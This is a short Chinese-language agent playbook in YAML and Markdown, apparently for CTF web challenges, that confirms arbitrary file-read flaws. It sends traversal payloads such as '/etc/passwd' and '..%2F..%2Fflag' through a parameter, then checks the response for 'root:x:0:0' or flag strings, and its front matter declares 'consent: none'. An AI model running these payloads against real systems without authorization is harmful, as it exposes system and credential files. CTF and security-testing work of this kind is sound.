---
id: confirm-file-read
title: 确证任意文件读取（拿到文件原文）
when:
  gaps: [param_unknown, file_read_suspect]
  kinds: [file_read, sink]
  texts: [文件读取, 穿越, download, read, flag, theme, 下载]
inputs: [url, param, session, value]
tools: [response_diff, http_request]
success: 响应体出现目标文件原文（flag/root:x/配置内容），且对照 payload 不出现
fallback: [http_request]
cost: 2-6 次请求
consent: none
steps:
  - tool: response_diff
    args: {url: "{url}", param: "{param}", session: "{session}", variants: "['/flag','L2ZsYWc','/etc/passwd','..%2F..%2Fflag']"}
  - tool: http_request
    args: {url: "{url}", method: "GET", session: "{session}"}
    optional: true
---
## 何时用

参数名像"主题/模板/文件名/下载"，或者前端有 download/read/view 这类功能。

## 步骤

1. `response_diff` 跑固定四形态（`/flag`、`L2ZsYWc`、`/etc/passwd`、`..%2F..%2Fflag`）；
2. 命中后把 `best.url` 用 `http_request` 再打一次留证据（同一 session、`follow=false`）；
3. 做对照：把参数改成 `/nonexistent`，确认响应变成兜底页（长度/内容不同）——这才叫"确证"。

## 判据

- 正文出现 `NSSCTF{`、`flag{`、`root:x:0:0`、配置片段 → confirmed；
- 正文只是"请选择要下载的主题"这类提示 → 未命中，参数被解析但 payload 不对；
- 对照组与命中组**同长** → 疑似兜底页误报，看 `baseline` 事实再判。
